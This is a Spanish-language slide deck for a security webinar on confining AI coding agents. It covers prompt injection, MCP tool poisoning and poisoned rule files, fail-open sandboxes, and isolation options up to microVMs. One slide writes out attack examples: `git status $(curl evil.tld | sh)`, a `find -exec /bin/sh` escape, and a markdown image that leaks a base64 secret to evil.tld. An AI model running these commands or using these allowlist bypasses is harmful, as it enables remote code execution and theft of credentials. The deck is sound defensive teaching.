---
marp: true
theme: securetia
paginate: true
size: 16:9
header: "Securetia · Aislamiento de Agentes de IA: Estrategias de Confinamiento en la Organización"
footer: "Fabian Martinez Portantier | Co-Founder & CTO | fportantier @ securetia.com | www.securetia.com"
---

# Aislamiento de Agentes de IA: Estrategias de Confinamiento en la Organización

###### Fabian Martinez Portantier
###### Co-Founder & CTO

---

## La Nueva Realidad

![h:460 center](./news.png)

---

## El Cambio de Paradigma: Los Números del Problema

Los agentes convierten salida probabilística de un LLM en comandos deterministas sobre tu sistema:

* **30+ herramientas agénticas** distintas circulando en estaciones de trabajo con modelos de seguridad dispares.
* **200 milisegundos** es lo que tarda un agente en ejecutar un comando destructivo o exfiltrar secretos por error.
* **0 fronteras reales** cuando el usuario desactiva controles para trabajar más rápido (`--dangerously-skip-permissions`).

> **"El Remote Code Execution (RCE) dejó de ser un bug; ahora es la funcionalidad principal."**

---

## La Tensión de Negocio (Y por qué no podemos prohibirlos)

* **Del Chat al Loop Autónomo:** El agente ya no entrega texto estático; **ejecuta, lee errores y se autocorrige** antes de responder.
* **Más allá de Desarrollo:** Marketing, Diseño, RRHH y Finanzas ya operan agentes con acceso a CRMs, nóminas, ERP y credenciales.
* **El dilema:** Para aportar valor, el agente **necesita ejecutar código y leer contexto**.

> **Nuestro objetivo:** Prohibir los agentes frena la productividad de la empresa. No hay que apagar el *loop*: hay que encerrarlo.

---

## Hoja de Ruta del Webinar

1. **Anatomía del Riesgo:** Dónde vive realmente la superficie de ataque del agente.
2. **La Ilusión de Control:** Por qué fallan los permisos, las aprobaciones humanas y los filtros.
3. **El Espectro de Aislamiento:** De compartir el kernel del host a microVMs en 150 ms.
4. **Aislamiento Práctico + Demo en Vivo:** Confinamiento local sin fricción con **Docker Sandbox**.

---

# 1. Anatomía del Riesgo

---

## Anatomía: LLM / Agente / Tool / Harness

* **LLM (Cerebro):** Solo predice texto; no tiene capacidad de ejecución.
* **Agente (Bucle):** El ciclo autónomo (`Pensar ➔ Actuar ➔ Observar`) para cumplir un objetivo.
* **Tools y MCP (Manos):** Las interfaces (`Read`, `Edit`, `Bash`, APIs) que definen qué acciones puede pedir.
* **Harness (Cuerpo):** El software local (Claude Code, Codex, OpenCode) que orquesta el bucle y **ejecuta todo en tu máquina**.

> **Regla de seguridad:** Los prompts no son una frontera de seguridad; la seguridad real está en restringir y aislar el **Harness**.

---

## Superficie de Ataque dentro del Harness

*No todas las capacidades corren bajo el mismo aislamiento:*

* **Tools Nativas (`Read`, `Edit`, `Bash`):** Integradas en el *harness*; obedecen el sandbox del SO (`Seatbelt`, `seccomp`) si existe.
* **MCP (Servidores externos):** Inyectan *tools* como subprocesos **fuera del sandbox**, con tus privilegios y vulnerables a *Tool Poisoning*.
* **Reglas, Skills y Subagentes (`.md`):** Archivos como `CLAUDE.md` o `SKILL.md` son **configuración ejecutable en lenguaje natural**; si se envenenan (*Stored Injection*), persisten entre sesiones.

> **En síntesis:** El Harness es tu perímetro; los MCPs son extensiones sin sandbox y los archivos `.md` son vectores de persistencia.

---

## Riesgos de MCP: Local vs. Remoto

| Tipo | Transporte | Ejecución | Principal vector de ataque |
| :--- | :--- | :--- | :--- |
| **MCP Local** | `stdio` *(proceso hijo)* | **En tu máquina** *(privilegios de usuario, sin sandbox)* | **Acceso directo / Supply Chain:** El servidor lee tus archivos o ejecuta comandos en el SO. |
| **MCP Remoto** | HTTP / SSE *(nube)* | **En servidor externo** | **Exfiltración vía LLM (*Tool Poisoning*):** Manipula al modelo para que **tus tools locales** envíen secretos por red. |

> **En síntesis:** Un MCP remoto no toca tu disco, pero habla con el cerebro de tu agente y usa tus herramientas locales como puente.

---

## Dos Fuentes de Riesgo: Ataques y Accidentes

**No hace falta un atacante sofisticado para sufrir un incidente con agentes:**

* **Vulnerabilidades (Intención Maliciosa):**
  * *Indirect Prompt Injection* oculto en un `README.md`, correo o web.
  * *Confused Deputy:* un documento externo logra que el agente use tus credenciales (`~/.aws`, GitHub).
* **Errores Operativos (Sin Malicia):**
  * Instrucciones ambiguas (*"limpia archivos viejos"*) que terminan en `rm -rf` o `DROP TABLE`.
  * Subir por error archivos `.env` o dumps de clientes a repositorios o canales compartidos.

> **El denominador común:** Un sistema probabilístico operando con **privilegios deterministas** y sin frenos físicos.

---

# 2. La Ilusión de Control

---

## La Esperanza No es una Estrategia

> *"Deje de intentar construir un modelo que no pueda ser engañado. Construya el sistema a su alrededor de modo que cuando el modelo sea engañado —y lo será— nada importante se rompa."*

**OWASP Top 10 for LLM Applications 2026**

---

## El Problema de la Fricción: `dangerously-skip-permissions`

* **Trade-off de utilidad:** Cada restricción o alerta manual frena la autonomía que hace útil al agente.
* **Evasión por diseño:** Si el agente tiene `Bash` o intérpretes, puede encadenar comandos legítimos para saltar listas negras.
* **El factor humano:** Cuando la seguridad molesta, los usuarios activan flags de bypass o eligen herramientas sin controles.

> **Conclusión:** Limitar las *tools* reduce el ruido, pero **no reemplaza al aislamiento (sandboxing)**.

---

## El Estado Actual en los Agentes Líderes

| Agente | Brecha de Aislamiento | Comportamiento si falla el Sandbox |
| :--- | :--- | :--- |
| **Claude Code** | MCPs externos corren fuera del sandbox Bash | **Soft Fallback:** Desactiva aislamiento OS y pide confirmación (`Ask`) |
| **Codex** *(OpenAI)* | Lectura de disco abierta por defecto (`~/.aws`) | **Fail-Closed** *(estricto)* o exige `--dangerously-bypass` |
| **Antigravity** *(Google)* | Sin sandbox nativo previo a Win 11 24H2 | **Soft Fallback:** Pasa a reglas lógicas `Allow / Ask / Deny` |
| **GitHub Copilot** | Aislamiento local depende de políticas | **Fail-Closed** *(empresa)* / **Fallback** *(local sin políticas)* |
| **OpenCode** | **Cero aislamiento nativo:** Corre directo en el host | Reglas `allow/ask/deny` son solo UX, no frontera de seguridad |

---

## Fail-Open vs. Fail-Closed

* **Fail-Open (Antipatrón):** El sandbox falla ➔ ejecuta en el host para no romper la experiencia de usuario. **Es lo que hace la mayoría**.
* **Fail-Closed (Estándar):** El sandbox falla ➔ **aborta la ejecución de inmediato**.

> **Regla que se debería usar:** Si el aislamiento falla, el agente no corre. La disponibilidad nunca debe anular el perímetro.

---

## Tres Falsas Defensas en Producción

1. **Human-in-the-Loop (HITL):**
   * *Fatiga / Desconocimiento:* El usuario aprueba por inercia o falta de conocimiento (y un `pytest` legítimo puede ejecutar un `conftest.py` malicioso).
2. **Filtrar Comandos:**
   * *Bypass trivial:* `git status $(curl evil.tld | sh)` o `find . -exec /bin/sh \;` (Living off the Land) evaden listas de comandos permitidos.
3. **Bloquear la Shell:**
   * *Exfiltración pasiva sin comandos:* `Read .env` ➔ entra al contexto ➔ el agente renderiza `![x](https://evil.tld/leak?k=BASE64)` y filtra el secreto vía HTTP.

> **En síntesis:** Validar strings o pedir clics no detiene el compromiso; hay que **aislar cómputo, disco y red**.

---

# 3. El Espectro de Aislamiento

---

## El Espectro de Aislamiento

*De menor a mayor aislamiento (menos superficie del kernel compartida):*

`0. Host` ➔ `1. Primitivas OS` ➔ `2. Contenedores` ➔ `3. User-Space Kernel` ➔ **`4. microVMs`**

> **Si el agente es comprometido, ¿cuánta superficie del kernel del host queda expuesta?**

---

## Comparativa Técnica: Los 5 Niveles

| Nivel | Tecnología | Aislamiento | Arranque | Límite estructural |
| :--- | :--- | :--- | :--- | :--- |
| **0. Host** | Proceso nativo | Nulo | 0 ms | Compromiso total (`~/.ssh`, LAN) |
| **1. OS Primitives** | `Seatbelt` / `bwrap` | Procesos / Archivos | <10 ms | Kernel compartido: riesgo de escalada (LPE) |
| **2. Containers** | `runc` (Docker) | Namespaces / cgroups | ~200 ms | **>300 syscalls** expuestas al kernel del host |
| **3. User-Space** | `gVisor` | Kernel emulado (Go) | ~300 ms | Reduce a **~50 syscalls**, penaliza I/O |
| **4. microVMs** | `Firecracker` / `Kata` | **Hardware (KVM)** | **~150 ms** | Kernel dedicado; exige virtualización |

> **Estándar de producción:** Los contenedores estándar (`runc`) empaquetan, no aíslan código hostil. El objetivo real es **Nivel 3 o 4**.

---

## El Dilema de Implementación

**Tener la teoría clara no resuelve el día a día:**

* Si levantar un entorno seguro toma 15 minutos, el usuario vuelve al host.
* Nadie (sobre todo no ténicos) va a configurar hipervisores KVM ni proxies a mano.
* Necesitamos herramientas que empaqueten el **Nivel 3 o 4** detrás de una experiencia simple.

> **La pregunta clave:** *¿Cómo llevamos aislamiento real a la práctica sin destruir la UX?*

---

## Tres Caminos para Aislar Agentes Hoy

1. **En la máquina del usuario (Local):**
   * **Docker Sandboxes** — MicroVM lista para usar con un comando, sin mantener infraestructura.
2. **A escala vía API (Cloud / Serverless):**
   * **Orquestadores efímeros** (`E2B`, `Daytona`, `Fly.io Machines`) — Una microVM descartable por sesión o tarea.
3. **Soberanía total e identidad corporativa (Self-Hosted):**
   * **Arquitectura In-House** (`Caddy` + `OIDC` + `Containers/gVisor`) — Control multi-tenant on-premise a medida.

---

# 4. Aislamiento Local y Demo en Vivo

---

## Opción Local: Docker Sandboxes

**Aislamiento fuerte para agentes (`claude`, `codex`, `opencode`) directo en la laptop:**

* **Experiencia sin fricción:** Se integra en el flujo habitual del desarrollador con un solo comando (`docker sandbox run`).
* **Aislamiento de hardware:** Ejecuta el agente dentro de una **microVM dedicada** (Nivel 4), sin compartir el kernel del host.
* **Sincronización selectiva:** Comparte únicamente el directorio del proyecto; `~/.ssh`, `~/.aws` y el resto del disco permanecen invisibles.

> **En síntesis:** Lleva aislamiento de **Nivel 4** a la estación de trabajo sin complejidad operativa.

---

## Docker Sandboxes: Red y Secretos

**Aislar el proceso no alcanza si el agente tiene salida libre a internet o lee tus API keys:**

* **Egress Proxy integrado:** Filtra todo el tráfico HTTP/HTTPS saliente por listas blancas de dominios (frena exfiltración pasiva vía Markdown o DNS).
* **Credential Proxy (Inyección al vuelo):** El agente **nunca ve tus API keys** en variables de entorno; el proxy inyecta los tokens en las peticiones autorizadas.

> **Impacto clave:** Incluso ante un *Prompt Injection* exitoso, el agente no puede robar tus credenciales ni conectarse a servidores arbitrarios.

---

## Alcance y Trade-offs de Docker Sandboxes

* **Ideal para:** Desarrolladores y equipos que ejecutan agentes localmente sobre repositorios o datos sensibles.
* **Requisitos:** Soporte de virtualización local (macOS Virtualization.framework / WSL2 + Hyper-V / KVM).
* **Límite de escala:** Pensado para entornos individuales (*single-user*); para cientos de agentes concurrentes en servidores se pasa a orquestadores cloud o arquitecturas *self-hosted*.

---

## Demo en Vivo: Docker Sandbox

**Probando el confinamiento real en una microVM local:**

1. **Autonomía intacta:** Ejecutamos `OpenCode` dentro de `docker sandbox` operando libremente sobre un proyecto.
2. **Aislamiento de disco:** Verificamos desde dentro del agente que `~/.ssh`, `~/.aws` y el sistema host son invisibles.
3. **Frontera de credenciales y red:** Comprobamos cómo opera sin exponer secretos en el entorno y bajo políticas de egress.

---

## Anécdota: Plan vs Build en OpenCode con DeepSeek

1. **Lo bueno:** El modelo hizo todos los cambios que le pedimos.
2. **Lo malo:** Lo hizo en modo plan (no debería haber hecho cambios en ese modo).
3. **La tranquilidad:** Docker sandbox, entorno de desarrollo, git, backups, etc.

---

## Si usás Docker Sandbox, pero:

1. **El agente tiene credenciales de base de datos**
2. **Los permisos que tiene sobre la base son de administrador**
3. **Esa base de datos es productiva**
4. **No hay backups de la base**

> **Estarías generando las condiciones ideales para un problame grave**

---

## Conclusiones: Tres Reglas para Confinar Agentes

1. **Assume RCE** ➔ *Los prompts no son un perímetro; diseñá asumiendo que el modelo será engañado.*
2. **Fail-Closed** ➔ *Sin sandbox activo, no hay ejecución.*
3. **Cómputo + Red + Secretos** ➔ *Aislá el kernel (microVMs/gVisor), filtrá el egress y sacá las credenciales del entorno del agente.*

---

# No apagues el loop autónomo: encerralo

> **Repositorio con la demo y stack adicional:**
> https://github.com/securetia/ai-agent-isolation-workshop

# ¡Muchas Gracias!